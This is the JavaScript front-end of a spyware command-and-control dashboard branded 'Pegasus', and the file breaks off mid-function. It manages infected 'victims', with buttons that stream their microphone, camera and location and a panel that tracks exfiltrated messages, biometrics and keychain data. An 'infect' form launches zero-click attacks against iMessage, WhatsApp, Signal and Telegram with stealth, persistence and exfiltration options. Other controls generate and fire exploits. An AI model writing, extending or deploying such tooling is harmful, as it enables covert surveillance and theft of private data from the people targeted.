// God-Tier Pegasus Modern Dashboard JavaScript

// Global variables
let victims = [];
let streams = [];
let exploits = [];
let statistics = {};
let currentSection = 'dashboard';
let websocket = null;
let charts = {};
let searchTimeouts = {};

// Initialize dashboard
document.addEventListener('DOMContentLoaded', function() {
    console.log('🔥 God-Tier Pegasus Dashboard Initialized');
    
    // Check authentication first
    if (!checkAuthentication()) {
        window.location.href = 'login.html';
        return;
    }
    
    // Initialize session management
    initializeSessionManagement();
    
    // Hide loading screen
    setTimeout(() => {
        document.getElementById('loading-screen').classList.add('hidden');
    }, 1500);
    
    // Initialize UI components
    initializeNavigation();
    initializeSearchAndFilters();
    initializeCharts();
    initializeWebSocket();
    
    // Load initial data
    loadAllData();
    
    // Set up auto-refresh
    setInterval(refreshData, 30000); // Refresh every 30 seconds
    
    // Set up real-time updates
    setupRealTimeUpdates();
    
    // Add activity to feed
    addActivity('System initialized successfully', 'info');
});

// Navigation Management
function initializeNavigation() {
    const menuItems = document.querySelectorAll('.menu-item');
    const sections = document.querySelectorAll('.content-section');
    const menuToggle = document.getElementById('menu-toggle');
    const sidebar = document.getElementById('sidebar');
    
    // Menu item click handlers
    menuItems.forEach(item => {
        item.addEventListener('click', () => {
            const section = item.dataset.section;
            switchSection(section);
        });
    });
    
    // Mobile menu toggle
    if (menuToggle) {
        menuToggle.addEventListener('click', () => {
            sidebar.classList.toggle('collapsed');
        });
    }
    
    // Close sidebar when clicking outside on mobile
    document.addEventListener('click', (e) => {
        if (window.innerWidth <= 1024) {
            if (!sidebar.contains(e.target) && !menuToggle.contains(e.target)) {
                sidebar.classList.add('collapsed');
            }
        }
    });
}

function switchSection(sectionName) {
    // Update menu items
    document.querySelectorAll('.menu-item').forEach(item => {
        item.classList.remove('active');
    });
    document.querySelector(`[data-section="${sectionName}"]`).classList.add('active');
    
    // Update content sections
    document.querySelectorAll('.content-section').forEach(section => {
        section.classList.remove('active');
    });
    document.getElementById(`${sectionName}-section`).classList.add('active');
    
    currentSection = sectionName;
    
    // Load section-specific data
    if (sectionName === 'analytics') {
        updateAnalyticsCharts();
    }
    
    // Close mobile sidebar
    if (window.innerWidth <= 1024) {
        document.getElementById('sidebar').classList.add('collapsed');
    }
}

// Search and Filter Management
function initializeSearchAndFilters() {
    // Victims search and filter
    const victimsSearch = document.getElementById('victims-search');
    const victimsFilter = document.getElementById('victims-filter');
    
    if (victimsSearch) {
        victimsSearch.addEventListener('input', (e) => {
            clearTimeout(searchTimeouts.victims);
            searchTimeouts.victims = setTimeout(() => {
                filterVictims(e.target.value, victimsFilter.value);
            }, 300);
        });
    }
    
    if (victimsFilter) {
        victimsFilter.addEventListener('change', (e) => {
            filterVictims(victimsSearch.value, e.target.value);
        });
    }
    
    // Streams search and filter
    const streamsSearch = document.getElementById('streams-search');
    const streamsFilter = document.getElementById('streams-filter');
    
    if (streamsSearch) {
        streamsSearch.addEventListener('input', (e) => {
            clearTimeout(searchTimeouts.streams);
            searchTimeouts.streams = setTimeout(() => {
                filterStreams(e.target.value, streamsFilter.value);
            }, 300);
        });
    }
    
    if (streamsFilter) {
        streamsFilter.addEventListener('change', (e) => {
            filterStreams(streamsSearch.value, e.target.value);
        });
    }
    
    // Exploits search and filter
    const exploitsSearch = document.getElementById('exploits-search');
    const exploitsFilter = document.getElementById('exploits-filter');
    
    if (exploitsSearch) {
        exploitsSearch.addEventListener('input', (e) => {
            clearTimeout(searchTimeouts.exploits);
            searchTimeouts.exploits = setTimeout(() => {
                filterExploits(e.target.value, exploitsFilter.value);
            }, 300);
        });
    }
    
    if (exploitsFilter) {
        exploitsFilter.addEventListener('change', (e) => {
            filterExploits(exploitsSearch.value, e.target.value);
        });
    }
}

// WebSocket Management
function initializeWebSocket() {
    try {
        const protocol = window.location.protocol === 'https:' ? 'wss:' : 'ws:';
        const wsUrl = `${protocol}//${window.location.host}/ws`;
        
        websocket = new WebSocket(wsUrl);
        
        websocket.onopen = function() {
            console.log('🌐 WebSocket connected');
            updateConnectionStatus(true);
            addActivity('Real-time connection established', 'success');
        };
        
        websocket.onmessage = function(event) {
            try {
                const data = JSON.parse(event.data);
                handleWebSocketMessage(data);
            } catch (error) {
                console.error('Error parsing WebSocket message:', error);
            }
        };
        
        websocket.onclose = function() {
            console.log('🌐 WebSocket disconnected');
            updateConnectionStatus(false);
            addActivity('Real-time connection lost', 'warning');
            
            // Attempt to reconnect after 5 seconds
            setTimeout(initializeWebSocket, 5000);
        };
        
        websocket.onerror = function(error) {
            console.error('WebSocket error:', error);
            addActivity('Connection error occurred', 'error');
        };
    } catch (error) {
        console.error('Failed to initialize WebSocket:', error);
        addActivity('Real-time features unavailable', 'warning');
    }
}

function handleWebSocketMessage(data) {
    switch (data.type) {
        case 'victim_update':
            updateVictimData(data.payload);
            break;
        case 'stream_update':
            updateStreamData(data.payload);
            break;
        case 'exploit_update':
            updateExploitData(data.payload);
            break;
        case 'statistics_update':
            updateStatistics(data.payload);
            break;
        case 'notification':
            showNotification(data.message, data.level || 'info');
            break;
    }
}

function updateConnectionStatus(connected) {
    const statusElement = document.getElementById('connection-status');
    if (statusElement) {
        statusElement.className = `connection-status ${connected ? 'connected' : 'disconnected'}`;
        statusElement.querySelector('span').textContent = connected ? 'Connected' : 'Disconnected';
    }
}

// Data Loading Functions
async function loadAllData() {
    try {
        await Promise.all([
            loadVictims(),
            loadStreams(),
            loadExploits(),
            loadStatistics()
        ]);
        addActivity('All data loaded successfully', 'success');
    } catch (error) {
        console.error('Error loading data:', error);
        addActivity('Error loading some data', 'error');
    }
}

async function loadVictims() {
    try {
        const response = await fetch('/api/victims');
        if (response.ok) {
            victims = await response.json();
            updateVictimsTable();
            updateStats();
        } else {
            throw new Error(`HTTP ${response.status}`);
        }
    } catch (error) {
        console.error('Failed to load victims:', error);
        showNotification('Failed to load victims data', 'error');
    }
}

async function loadStreams() {
    try {
        const response = await fetch('/api/streams');
        if (response.ok) {
            streams = await response.json();
            updateStreamsTable();
        } else {
            throw new Error(`HTTP ${response.status}`);
        }
    } catch (error) {
        console.error('Failed to load streams:', error);
        showNotification('Failed to load streams data', 'error');
    }
}

async function loadExploits() {
    try {
        const response = await fetch('/api/exploits');
        if (response.ok) {
            exploits = await response.json();
            updateExploitsTable();
        } else {
            throw new Error(`HTTP ${response.status}`);
        }
    } catch (error) {
        console.error('Failed to load exploits:', error);
        showNotification('Failed to load exploits data', 'error');
    }
}

async function loadStatistics() {
    try {
        const response = await fetch('/api/statistics');
        if (response.ok) {
            statistics = await response.json();
            updateStatistics();
        } else {
            throw new Error(`HTTP ${response.status}`);
        }
    } catch (error) {
        console.error('Failed to load statistics:', error);
        showNotification('Failed to load statistics', 'error');
    }
}

// Table Update Functions
function updateVictimsTable(filteredVictims = null) {
    const tbody = document.getElementById('victims-tbody');
    if (!tbody) return;
    
    const data = filteredVictims || victims;
    tbody.innerHTML = '';
    
    if (data.length === 0) {
        tbody.innerHTML = '<tr><td colspan="7" class="text-center">No victims found</td></tr>';
        return;
    }
    
    data.forEach(victim => {
        const row = document.createElement('tr');
        row.innerHTML = `
            <td>
                <div class="device-info">
                    <i class="fas fa-mobile-alt"></i>
                    <span>${victim.device_id}</span>
                </div>
            </td>
            <td>
                <span class="platform-badge platform-${victim.platform}">
                    ${victim.platform}
                </span>
            </td>
            <td>
                <span class="app-badge app-${victim.app_used}">
                    ${victim.app_used}
                </span>
            </td>
            <td>${formatDate(victim.first_seen)}</td>
            <td>${formatDate(victim.last_seen)}</td>
            <td><span class="status-${victim.status}">${victim.status}</span></td>
            <td>
                <div class="action-buttons">
                    <button class="action-button stream" onclick="streamData('${victim.device_id}', 'microphone')" title="Microphone">
                        <i class="fas fa-microphone"></i>
                    </button>
                    <button class="action-button stream" onclick="streamData('${victim.device_id}', 'camera')" title="Camera">
                        <i class="fas fa-camera"></i>
                    </button>
                    <button class="action-button stream" onclick="streamData('${victim.device_id}', 'location')" title="Location">
                        <i class="fas fa-map-marker-alt"></i>
                    </button>
                    <button class="action-button" onclick="updateVictimStatus('${victim.device_id}', 'inactive')" title="Stop">
                        <i class="fas fa-stop"></i>
                    </button>
                </div>
            </td>
        `;
        tbody.appendChild(row);
    });
}

function updateStreamsTable(filteredStreams = null) {
    const tbody = document.getElementById('streams-tbody');
    if (!tbody) return;
    
    const data = filteredStreams || streams;
    tbody.innerHTML = '';
    
    if (data.length === 0) {
        tbody.innerHTML = '<tr><td colspan="5" class="text-center">No streams found</td></tr>';
        return;
    }
    
    data.forEach(stream => {
        const row = document.createElement('tr');
        row.innerHTML = `
            <td>
                <div class="device-info">
                    <i class="fas fa-mobile-alt"></i>
                    <span>${stream.device_id}</span>
                </div>
            </td>
            <td>
                <span class="stream-type stream-${stream.type}">
                    <i class="fas fa-${getStreamIcon(stream.type)}"></i>
                    ${stream.type}
                </span>
            </td>
            <td>${formatDate(stream.timestamp)}</td>
            <td>${formatBytes(stream.size)}</td>
            <td>
                <div class="action-buttons">
                    <button class="action-button" onclick="viewStream('${stream.device_id}', '${stream.type}')" title="View">
                        <i class="fas fa-eye"></i>
                    </button>
                    <button class="action-button" onclick="downloadStream('${stream.device_id}', '${stream.type}')" title="Download">
                        <i class="fas fa-download"></i>
                    </button>
                </div>
            </td>
        `;
        tbody.appendChild(row);
    });
}

function updateExploitsTable(filteredExploits = null) {
    const tbody = document.getElementById('exploits-tbody');
    if (!tbody) return;
    
    const data = filteredExploits || exploits;
    tbody.innerHTML = '';
    
    if (data.length === 0) {
        tbody.innerHTML = '<tr><td colspan="6" class="text-center">No exploits found</td></tr>';
        return;
    }
    
    data.forEach(exploit => {
        const row = document.createElement('tr');
        row.innerHTML = `
            <td>
                <div class="exploit-name">
                    <strong>${exploit.name}</strong>
                </div>
            </td>
            <td>
                <span class="app-badge app-${exploit.target_app}">
                    ${exploit.target_app}
                </span>
            </td>
            <td>
                <span class="exploit-type type-${exploit.exploit_type}">
                    ${exploit.exploit_type}
                </span>
            </td>
            <td>
                <div class="success-rate">
                    <div class="rate-bar">
                        <div class="rate-fill" style="width: ${exploit.success_rate * 100}%"></div>
                    </div>
                    <span>${(exploit.success_rate * 100).toFixed(1)}%</span>
                </div>
            </td>
            <td>${exploit.last_used ? formatDate(exploit.last_used) : 'Never'}</td>
            <td>
                <div class="action-buttons">
                    <button class="action-button exploit" onclick="useExploit('${exploit.id}')" title="Use Exploit">
                        <i class="fas fa-play"></i>
                    </button>
                    <button class="action-button" onclick="viewExploit('${exploit.id}')" title="View Details">
                        <i class="fas fa-info-circle"></i>
                    </button>
                </div>
            </td>
        `;
        tbody.appendChild(row);
    });
}

// Filtering Functions
function filterVictims(searchTerm, statusFilter) {
    let filtered = victims;
    
    if (searchTerm) {
        filtered = filtered.filter(victim => 
            victim.device_id.toLowerCase().includes(searchTerm.toLowerCase()) ||
            victim.platform.toLowerCase().includes(searchTerm.toLowerCase()) ||
            victim.app_used.toLowerCase().includes(searchTerm.toLowerCase())
        );
    }
    
    if (statusFilter !== 'all') {
        filtered = filtered.filter(victim => victim.status === statusFilter);
    }
    
    updateVictimsTable(filtered);
}

function filterStreams(searchTerm, typeFilter) {
    let filtered = streams;
    
    if (searchTerm) {
        filtered = filtered.filter(stream => 
            stream.device_id.toLowerCase().includes(searchTerm.toLowerCase()) ||
            stream.type.toLowerCase().includes(searchTerm.toLowerCase())
        );
    }
    
    if (typeFilter !== 'all') {
        filtered = filtered.filter(stream => stream.type === typeFilter);
    }
    
    updateStreamsTable(filtered);
}

function filterExploits(searchTerm, appFilter) {
    let filtered = exploits;
    
    if (searchTerm) {
        filtered = filtered.filter(exploit => 
            exploit.name.toLowerCase().includes(searchTerm.toLowerCase()) ||
            exploit.target_app.toLowerCase().includes(searchTerm.toLowerCase()) ||
            exploit.exploit_type.toLowerCase().includes(searchTerm.toLowerCase())
        );
    }
    
    if (appFilter !== 'all') {
        filtered = filtered.filter(exploit => exploit.target_app === appFilter);
    }
    
    updateExploitsTable(filtered);
}

// Statistics Update
function updateStatistics() {
    // Update main stats
    document.getElementById('active-infections').textContent = statistics.database_stats?.active_victims || 0;
    document.getElementById('data-streams').textContent = statistics.database_stats?.total_streams || 0;
    document.getElementById('exploits-ready').textContent = statistics.exploit_stats?.total_exploits || 0;
    document.getElementById('data-exfiltrated').textContent = formatBytes(statistics.database_stats?.total_data_size || 0);
    
    // Update detailed stats
    document.getElementById('total-infections').textContent = statistics.database_stats?.total_victims || 0;
    document.getElementById('commands-executed').textContent = statistics.database_stats?.total_commands || 0;
    document.getElementById('active-sessions').textContent = statistics.database_stats?.active_sessions || 0;
    document.getElementById('server-uptime').textContent = statistics.server_uptime || 'Running';
    
    // Update change indicators
    updateChangeIndicators();
}

function updateChangeIndicators() {
    // This would typically compare with previous values
    // For now, we'll simulate some changes
    const changes = {
        infections: Math.floor(Math.random() * 5),
        streams: Math.floor(Math.random() * 3),
        exploits: Math.floor(Math.random() * 2),
        data: Math.floor(Math.random() * 1000)
    };
    
    document.getElementById('infections-change').textContent = `+${changes.infections}`;
    document.getElementById('streams-change').textContent = `${changes.streams} active`;
    document.getElementById('exploits-change').textContent = `${changes.exploits} new`;
    document.getElementById('data-change').textContent = `+${changes.data} MB`;
}

// Chart Management
function initializeCharts() {
    // Initialize infection trend chart
    const infectionCtx = document.getElementById('infection-chart');
    if (infectionCtx) {
        charts.infection = new Chart(infectionCtx, {
            type: 'line',
            data: {
                labels: ['6h ago', '5h ago', '4h ago', '3h ago', '2h ago', '1h ago', 'Now'],
                datasets: [{
                    label: 'Infections',
                    data: [2, 4, 3, 6, 8, 5, 7],
                    borderColor: '#ff4444',
                    backgroundColor: 'rgba(255, 68, 68, 0.1)',
                    tension: 0.4,
                    fill: true
                }]
            },
            options: {
                responsive: true,
                maintainAspectRatio: false,
                plugins: {
                    legend: {
                        display: false
                    }
                },
                scales: {
                    y: {
                        beginAtZero: true,
                        grid: {
                            color: 'rgba(255, 255, 255, 0.1)'
                        },
                        ticks: {
                            color: '#cccccc'
                        }
                    },
                    x: {
                        grid: {
                            color: 'rgba(255, 255, 255, 0.1)'
                        },
                        ticks: {
                            color: '#cccccc'
                        }
                    }
                }
            }
        });
    }
}

function updateAnalyticsCharts() {
    // Platform distribution chart
    const platformCtx = document.getElementById('platform-chart');
    if (platformCtx && !charts.platform) {
        charts.platform = new Chart(platformCtx, {
            type: 'doughnut',
            data: {
                labels: ['iOS', 'Android', 'Windows', 'macOS', 'Linux'],
                datasets: [{
                    data: [35, 30, 20, 10, 5],
                    backgroundColor: [
                        '#ff4444',
                        '#4caf50',
                        '#2196f3',
                        '#ff9800',
                        '#9c27b0'
                    ]
                }]
            },
            options: {
                responsive: true,
                maintainAspectRatio: false,
                plugins: {
                    legend: {
                        position: 'bottom',
                        labels: {
                            color: '#cccccc'
                        }
                    }
                }
            }
        });
    }
    
    // Success rates chart
    const successCtx = document.getElementById('success-chart');
    if (successCtx && !charts.success) {
        charts.success = new Chart(successCtx, {
            type: 'bar',
            data: {
                labels: ['iMessage', 'WhatsApp', 'Signal', 'Telegram', 'SMS'],
                datasets: [{
                    label: 'Success Rate (%)',
                    data: [95, 87, 78, 82, 90],
                    backgroundColor: '#ff4444'
                }]
            },
            options: {
                responsive: true,
                maintainAspectRatio: false,
                plugins: {
                    legend: {
                        display: false
                    }
                },
                scales: {
                    y: {
                        beginAtZero: true,
                        max: 100,
                        grid: {
                            color: 'rgba(255, 255, 255, 0.1)'
                        },
                        ticks: {
                            color: '#cccccc'
                        }
                    },
                    x: {
                        grid: {
                            color: 'rgba(255, 255, 255, 0.1)'
                        },
                        ticks: {
                            color: '#cccccc'
                        }
                    }
                }
            }
        });
    }
}

// Infection Functions
async function infectTarget() {
    const targetId = document.getElementById('target-id').value;
    const targetApp = document.getElementById('target-app').value;
    const exploitType = document.getElementById('exploit-type').value;
    const enablePersistence = document.getElementById('enable-persistence').checked;
    const enableStealth = document.getElementById('enable-stealth').checked;
    const enableExfiltration = document.getElementById('enable-exfiltration').checked;
    
    if (!targetId) {
        showNotification('Please enter a target identifier', 'warning');
        return;
    }
    
    const button = document.getElementById('infect-button');
    const originalText = button.innerHTML;
    button.innerHTML = '<i class="fas fa-spinner fa-spin"></i> Launching Attack...';
    button.disabled = true;
    
    try {
        const response = await fetch('/api/infect', {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json'
            },
            body: JSON.stringify({
                target_id: targetId,
                app: targetApp,
                exploit_type: exploitType,
                options: {
                    persistence: enablePersistence,
                    stealth: enableStealth,
                    exfiltration: enableExfiltration
                }
            })
        });
        
        if (response.ok) {
            const result = await response.json();
            showNotification(`🎯 Attack launched successfully! Exploit: ${result.exploit_used}`, 'success');
            addActivity(`New attack launched against ${targetId}`, 'success');
            
            // Clear form
            clearInfectForm();
            
            // Refresh data
            refreshData();
        } else {
            const error = await response.json();
            showNotification(`❌ Attack failed: ${error.error}`, 'error');
            addActivity(`Attack failed: ${error.error}`, 'error');
        }
    } catch (error) {
        console.error('Error launching attack:', error);
        showNotification('❌ Attack failed: Network error', 'error');
        addActivity('Attack failed: Network error', 'error');
    } finally {
        button.innerHTML = originalText;
        button.disabled = false;
    }
}

function clearInfectForm() {
    document.getElementById('target-id').value = '';
    document.getElementById('target-app').value = 'imessage';
    document.getElementById('exploit-type').value = 'zero_click';
    document.getElementById('enable-persistence').checked = true;
    document.getElementById('enable-stealth').checked = true;
    document.getElementById('enable-exfiltration').checked = true;
    updateAttackPreview();
}

function updateAttackPreview() {
    const targetId = document.getElementById('target-id').value;
    const targetApp = document.getElementById('target-app').value;
    const exploitType = document.getElementById('exploit-type').value;
    const enablePersistence = document.getElementById('enable-persistence').checked;
    const enableStealth = document.getElementById('enable-stealth').checked;
    const enableExfiltration = document.getElementById('enable-exfiltration').checked;
    
    const preview = document.getElementById('attack-preview');
    
    if (!targetId) {
        preview.innerHTML = '<p>Configure your attack parameters to see the preview</p>';
        return;
    }
    
    preview.innerHTML = `
        <div class="preview-item">
            <strong>Target:</strong> ${targetId}
        </div>
        <div class="preview-item">
            <strong>Application:</strong> ${targetApp}
        </div>
        <div class="preview-item">
            <strong>Exploit Type:</strong> ${exploitType}
        </div>
        <div class="preview-item">
            <strong>Options:</strong>
            <ul>
                <li>Persistence: ${enablePersistence ? 'Enabled' : 'Disabled'}</li>
                <li>Stealth Mode: ${enableStealth ? 'Enabled' : 'Disabled'}</li>
                <li>Data Exfiltration: ${enableExfiltration ? 'Enabled' : 'Disabled'}</li>
            </ul>
        </div>
    `;
}

// Stream Functions
async function streamData(deviceId, streamType) {
    try {
        const response = await fetch(`/api/stream/${deviceId}/${streamType}`);
        if (response.ok) {
            const result = await response.json();
            showNotification(`📡 Streaming ${streamType} from ${deviceId}`, 'info');
            addActivity(`Started ${streamType} stream from ${deviceId}`, 'info');
            
            // Open stream in new window
            window.open(`/api/stream/${deviceId}/${streamType}`, '_blank');
        } else {
            showNotification('❌ Failed to start stream', 'error');
        }
    } catch (error) {
        console.error('Error streaming data:', error);
        showNotification('❌ Stream failed: Network error', 'error');
    }
}

async function updateVictimStatus(deviceId, status) {
    try {
        const response = await fetch(`/api/victim/${deviceId}/status`, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json'
            },
            body: JSON.stringify({ status: status })
        });
        
        if (response.ok) {
            showNotification(`✅ Updated ${deviceId} status to ${status}`, 'success');
            addActivity(`Updated victim ${deviceId} status to ${status}`, 'info');
            refreshData();
        } else {
            showNotification('❌ Failed to update victim status', 'error');
        }
    } catch (error) {
        console.error('Error updating victim status:', error);
        showNotification('❌ Status update failed: Network error', 'error');
    }
}

function viewStream(deviceId, streamType) {
    window.open(`/api/stream/${deviceId}/${streamType}`, '_blank');
}

function downloadStream(deviceId, streamType) {
    const link = document.createElement('a');
    link.href = `/api/stream/${deviceId}/${streamType}?download=true`;
    link.download = `${deviceId}_${streamType}_${Date.now()}.bin`;
    link.click();
}

// Exploit Functions
async function useExploit(exploitId) {
    try {
        const response = await fetch(`/api/exploits/${exploitId}/use`, {
            method: 'POST'
        });
        
        if (response.ok) {
            showNotification('🔥 Exploit activated successfully!', 'success');
            addActivity(`Exploit ${exploitId} activated`, 'success');
            refreshData();
        } else {
            showNotification('❌ Failed to activate exploit', 'error');
        }
    } catch (error) {
        console.error('Error using exploit:', error);
        showNotification('❌ Exploit activation failed: Network error', 'error');
    }
}

function viewExploit(exploitId) {
    const exploit = exploits.find(e => e.id === exploitId);
    if (exploit) {
        showModal('Exploit Details', `
            <div class="exploit-details">
                <div class="detail-item">
                    <strong>Name:</strong> ${exploit.name}
                </div>
                <div class="detail-item">
                    <strong>Target App:</strong> ${exploit.target_app}
                </div>
                <div class="detail-item">
                    <strong>Type:</strong> ${exploit.exploit_type}
                </div>
                <div class="detail-item">
                    <strong>Success Rate:</strong> ${(exploit.success_rate * 100).toFixed(1)}%
                </div>
                <div class="detail-item">
                    <strong>Last Used:</strong> ${exploit.last_used ? formatDate(exploit.last_used) : 'Never'}
                </div>
                <div class="detail-item">
                    <strong>Description:</strong> ${exploit.description || 'No description available'}
                </div>
            </div>
        `);
    }
}

// System Functions
function refreshData() {
    console.log('🔄 Refreshing data...');
    addActivity('Refreshing all data', 'info');
    loadAllData();
}

async function cleanupOldData() {
    if (confirm('Are you sure you want to cleanup old data?')) {
        try {
            const response = await fetch('/api/cleanup', {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json'
                },
                body: JSON.stringify({ days: 30 })
            });
            
            if (response.ok) {
                const result = await response.json();
                showNotification(`✅ Cleanup completed: ${result.cleaned_streams} streams, ${result.cleaned_exploits} exploits`, 'success');
                addActivity('Old data cleanup completed', 'info');
                refreshData();
            } else {
                showNotification('❌ Cleanup failed', 'error');
            }
        } catch (error) {
            console.error('Error cleaning up data:', error);
            showNotification('❌ Cleanup failed: Network error', 'error');
        }
    }
}

async function backupDatabase() {
    try {
        const response = await fetch('/api/backup', {
            method: 'POST'
        });
        
        if (response.ok) {
            const result = await response.json();
            showNotification(`✅ Database backed up to: ${result.backup_path}`, 'success');
            addActivity('Database backup completed', 'info');
        } else {
            showNotification('❌ Backup failed', 'error');
        }
    } catch (error) {
        console.error('Error backing up database:', error);
        showNotification('❌ Backup failed: Network error', 'error');
    }
}

async function generateNewExploit() {
    try {
        const response = await fetch('/api/exploits/generate', {
            method: 'POST'
        });
        
        if (response.ok) {
            const result = await response.json();
            showNotification(`🧬 New exploit generated: ${result.exploit_name}`, 'success');
            addActivity(`New exploit generated: ${result.exploit_name}`, 'success');
            refreshData();
        } else {
            showNotification('❌ Failed to generate new exploit', 'error');
        }
    } catch (error) {
        console.error('Error generating new exploit:', error);
        showNotification('❌ Exploit generation failed: Network error', 'error');
    }
}

async function restartServer() {
    if (confirm('Are you sure you want to restart the server? This will disconnect all clients.')) {
        try {
            const response = await fetch('/api/restart', {
                method: 'POST'
            });
            
            if (response.ok) {
                showNotification('🔄 Server restart initiated', 'info');
                addActivity('Server restart initiated', 'warning');
            } else {
                showNotification('❌ Failed to restart server', 'error');
            }
        } catch (error) {
            console.error('Error restarting server:', error);
            showNotification('❌ Server restart failed: Network error', 'error');
        }
    }
}

async function exportReport() {
    try {
        const response = await fetch('/api/export/report', {
            method: 'POST'
        });
        
        if (response.ok) {
            const blob = await response.blob();
            const url = window.URL.createObjectURL(blob);
            const a = document.createElement('a');
            a.href = url;
            a.download = `pegasus-report-${new Date().toISOString().split('T')[0]}.pdf`;
            a.click();
            window.URL.revokeObjectURL(url);
            
            showNotification('📊 Report exported successfully', 'success');
            addActivity('Analytics report exported', 'info');
        } else {
            showNotification('❌ Failed to export report', 'error');
        }
    } catch (error) {
        console.error('Error exporting report:', error);
        showNotification('❌ Export failed: Network error', 'error');
    }
}

// Modal Management
function showModal(title, content, footer = '') {
    document.getElementById('modal-title').textContent = title;
    document.getElementById('modal-content').innerHTML = content;
    document.getElementById('modal-footer').innerHTML = footer;
    document.getElementById('modal-overlay').classList.add('show');
}

function closeModal() {
    document.getElementById('modal-overlay').classList.remove('show');
}

// Notification System
function showNotification(message, type = 'info') {
    const container = document.getElementById('notification-container');
    const notification = document.createElement('div');
    notification.className = `notification ${type}`;
    notification.innerHTML = `
        <div class="notification-content">
            <i class="fas fa-${getNotificationIcon(type)}"></i>
            <span>${message}</span>
        </div>
    `;
    
    container.appendChild(notification);
    
    // Trigger animation
    setTimeout(() => notification.classList.add('show'), 100);
    
    // Auto remove after 5 seconds
    setTimeout(() => {
        notification.classList.remove('show');
        setTimeout(() => container.removeChild(notification), 300);
    }, 5000);
}

function getNotificationIcon(type) {
    const icons = {
        success: 'check-circle',
        error: 'exclamation-circle',
        warning: 'exclamation-triangle',
        info: 'info-circle'
    };
    return icons[type] || 'info-circle';
}

// Activity Feed
function addActivity(message, type = 'info') {
    const feed = document.getElementById('activity-feed');
    if (!feed) return;
    
    const activity = document.createElement('div');
    activity.className = 'activity-item';
    activity.innerHTML = `
        <i class="fas fa-${getNotificationIcon(type)}"></i>
        <span>${message}</span>
        <small>${new Date().toLocaleTimeString()}</small>
    `;
    
    feed.insertBefore(activity, feed.firstChild);
    
    // Keep only last 10 activities
    while (feed.children.length > 10) {
        feed.removeChild(feed.lastChild);
    }
}

// Real-time Updates
function setupRealTimeUpdates() {
    // Simulate real-time updates
    setInterval(() => {
        updateStatistics();
        
        // Simulate new activities
        if (Math.random() < 0.1) {
            const activities = [
                'New victim connected',
                'Data stream updated',
                'Exploit executed successfully',
                'System health check completed'
            ];
            const randomActivity = activities[Math.floor(Math.random() * activities.length)];
            addActivity(randomActivity, 'info');
        }
    }, 10000);
}

// Utility Functions
function formatDate(dateString) {
    if (!dateString) return 'Never';
    const date = new Date(dateString);
    return date.toLocaleString();
}

function formatBytes(bytes) {
    if (bytes === 0) return '0 B';
    const k = 1024;
    const sizes = ['B', 'KB', 'MB', 'GB', 'TB'];
    const i = Math.floor(Math.log(bytes) / Math.log(k));
    return parseFloat((bytes / Math.pow(k, i)).toFixed(2)) + ' ' + sizes[i];
}

function getStreamIcon(type) {
    const icons = {
        microphone: 'microphone',
        camera: 'camera',
        location: 'map-marker-alt',
        biometrics: 'fingerprint',
        messages: 'comments',
        keychain: 'key'
    };
    return icons[type] || 'stream';
}

// Event Listeners
document.addEventListener('keydown', function(event) {
    // Ctrl+R or F5 to refresh
    if ((event.ctrlKey && event.key === 'r') || event.key === 'F5') {
        event.preventDefault();
        refreshData();
    }
    
    // Ctrl+I to infect
    if (event.ctrlKey && event.key === 'i') {
        event.preventDefault();
        switchSection('infect');
        document.getElementById('target-id').focus();
    }
    
    // Ctrl+E to view exploits
    if (event.ctrlKey && event.key === 'e') {
        event.preventDefault();
        switchSection('exploits');
    }
    
    // Ctrl+D for dashboard
    if (event.ctrlKey && event.key === 'd') {
        event.preventDefault();
        switchSection('dashboard');
    }
    
    // Escape to close modal
    if (event.key === 'Escape') {
        closeModal();
    }
});

// Form event listeners
document.addEventListener('DOMContentLoaded', function() {
    // Update attack preview on form changes
    const formInputs = ['target-id', 'target-app', 'exploit-type', 'enable-persistence', 'enable-stealth', 'enable-exfiltration'];
    formInputs.forEach(id => {
        const element = document.getElementById(id);
        if (element) {
            element.addEventListener('input', updateAttackPreview);
            element.addEventListener('change', updateAttackPreview);
        }
    });
});

// Error handling
window.addEventListener('error', function(event) {
    console.error('Dashboard error:', event.error);
    addActivity('JavaScript error occurred', 'error');
});

// Network status monitoring
window.addEventListener('online', function() {
    console.log('🌐 Network connection restored');
    addActivity('Network connection restored', 'success');
    refreshData();
});

window.addEventListener('offline', function() {
    console.log('🌐 Network connection lost');
    addActivity('Network connection lost', 'warning');
});

// Authentication and Session Management
function checkAuthentication() {
    const token = localStorage.getItem('pegasus_token');
    const sessionExpiry = localStorage.getItem('pegasus_session_expiry');
    
    if (!token || !sessionExpiry) {
        return false;
    }
    
    const now = new Date().getTime();
    const expiry = parseInt(sessionExpiry);
    
    if (now >= expiry) {
        clearSession();
        return false;
    }
    
    return true;
}

function initializeSessionManagement() {
    // Update user info in header
    updateUserInfo();
    
    // Set up session monitoring
    setInterval(checkSession, 60000); // Check every minute
    
    // Add logout functionality
    addLogoutButton();
    
    // Set up session warning
    setupSessionWarning();
}

function updateUserInfo() {
    const token = localStorage.getItem('pegasus_token');
    if (token) {
        try {
            const decoded = atob(token);
            const parts = decoded.split(':');
            const username = parts[0];
            
            const userInfo = document.querySelector('.user-info span');
            if (userInfo) {
                userInfo.textContent = username;
            }
        } catch (error) {
            console.error('Error decoding token:', error);
        }
    }
}

function checkSession() {
    if (!checkAuthentication()) {
        showNotification('Session expired. Please log in again.', 'warning');
        setTimeout(() => {
            window.location.href = 'login.html';
        }, 2000);
        return;
    }
    
    // Check if session is expiring soon (within 5 minutes)
    const sessionExpiry = localStorage.getItem('pegasus_session_expiry');
    const now = new Date().getTime();
    const expiry = parseInt(sessionExpiry);
    const timeLeft = expiry - now;
    
    if (timeLeft < 5 * 60 * 1000 && timeLeft > 0) {
        showSessionWarning(timeLeft);
    }
}

function setupSessionWarning() {
    const sessionExpiry = localStorage.getItem('pegasus_session_expiry');
    if (sessionExpiry) {
        const now = new Date().getTime();
        const expiry = parseInt(sessionExpiry);
        const timeLeft = expiry - now;
        
        if (timeLeft < 5 * 60 * 1000 && timeLeft > 0) {
            showSessionWarning(timeLeft);
        }
    }
}

function showSessionWarning(timeLeft) {
    const minutes = Math.floor(timeLeft / (1000 * 60));
    const seconds = Math.floor((timeLeft % (1000 * 60)) / 1000);
    
    showNotification(`Session expires in ${minutes}:${seconds.toString().padStart(2, '0')}. Click to extend.`, 'warning');
}

function addLogoutButton() {
    const userInfo = document.querySelector('.user-info');
    if (userInfo) {
        const logoutBtn = document.createElement('button');
        logoutBtn.innerHTML = '<i class="fas fa-sign-out-alt"></i>';
